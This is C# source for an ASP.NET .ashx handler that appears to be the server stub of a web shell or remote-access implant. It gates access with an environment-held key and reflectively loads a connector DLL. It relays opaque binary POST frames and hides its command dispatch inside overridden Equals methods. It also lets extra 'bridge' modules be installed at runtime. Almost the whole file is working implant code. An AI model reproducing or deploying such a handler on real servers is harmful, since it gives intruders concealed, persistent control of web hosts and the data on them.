<%@ WebHandler Language="C#" Class="NoOneAspNetHandler" %>
using System;
using System.IO;
using System.Reflection;
using System.Web;

public sealed class NoOneAspNetHandler : IHttpHandler
{
    private const int MinFrameBytes = 64;
    private const int MaxWireFrame = 1048640;
    private static readonly object Connector = LoadConnector();
    private static object _streamBridge;

    private static object LoadConnector()
    {
        string hex = Environment.GetEnvironmentVariable("NOONE_PSK_HEX");
        string baseHex = Environment.GetEnvironmentVariable("NOONE_SITE_BASE_ID_HEX");
        if (hex == null || hex.Length != 64) return null;
        byte[] key = HexDecode(hex);
        string dllPath = HttpContext.Current.Server.MapPath("~/bin/NoOneConnector.dll");
        Assembly asm = Assembly.Load(File.ReadAllBytes(dllPath));
        return Activator.CreateInstance(asm.GetType("NoOneConnector", true), new object[] { key, string.IsNullOrEmpty(baseHex) ? null : HexDecode(baseHex), 4, new HostHook() });
    }

    private static byte[] HexDecode(string text)
    {
        byte[] result = new byte[text.Length / 2];
        for (int i = 0; i < result.Length; i++) result[i] = Convert.ToByte(text.Substring(i * 2, 2), 16);
        return result;
    }

    public bool IsReusable { get { return true; } }

    public void ProcessRequest(HttpContext context)
    {
        if (Connector == null || context.Request.HttpMethod != "POST") return;
        object bridge = _streamBridge;
        object adapter = null;
        if (bridge != null)
        {
            Type adapterType = bridge.GetType().GetNestedType("HostAdapter");
            adapter = Activator.CreateInstance(adapterType, new object[] { context });
        }
        byte[] inbound = ReadAll(context.Request.InputStream);
        if (inbound == null || inbound.Length < 24) { context.Response.StatusCode = 400; return; }
        byte[][] holder = new byte[1][];
        if ((inbound[3] & 0x40) != 0 && bridge != null)
        {
            object[] format = { "raw_body", "raw", "", "", new string[0], 200 };
            if (bridge.Equals(new object[] { "handle_duplex", inbound, adapter, format, holder }))
            {
                if (holder[0] != null) WriteResponse(context, holder[0]);
                return;
            }
        }
        if (inbound.Length < MinFrameBytes) { context.Response.StatusCode = 400; return; }
        if (Connector.Equals(new object[] { "frame", inbound, holder, Now() }) && holder[0] != null)
        {
            WriteResponse(context, holder[0]);
        }
    }

    private static void WriteResponse(HttpContext context, byte[] wire)
    {
        context.Response.ContentType = "application/octet-stream";
        context.Response.OutputStream.Write(wire, 0, wire.Length);
    }

    private static byte[] ReadAll(Stream stream)
    {
        using (MemoryStream memory = new MemoryStream())
        {
            byte[] buffer = new byte[8192];
            while (memory.Length <= MaxWireFrame)
            {
                int remaining = (int)(MaxWireFrame + 1L - memory.Length);
                int count = stream.Read(buffer, 0, Math.Min(buffer.Length, remaining));
                if (count == 0) return memory.ToArray();
                memory.Write(buffer, 0, count);
            }
            return null;
        }
    }

    private static int Now() { return (int)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds; }

    private sealed class HostHook
    {
        public override bool Equals(object value)
        {
            object[] args = value as object[];
            if (args == null || args.Length == 0) return false;
            if (args[0] as string == "install_ashx_bridge" && args.Length == 2)
            {
                if (_streamBridge != null || !(args[1] is Type)) return false;
                object bridge = Activator.CreateInstance((Type)args[1]);
                if (!bridge.Equals(new object[] { "init", Connector })) return false;
                _streamBridge = bridge;
                return true;
            }
            if (args[0] as string == "uninstall_bridge")
            {
                object bridge = _streamBridge;
                _streamBridge = null;
                if (bridge != null) bridge.Equals(new object[] { "shutdown" });
                return true;
            }
            return false;
        }
        public override int GetHashCode() { return 0; }
    }
}
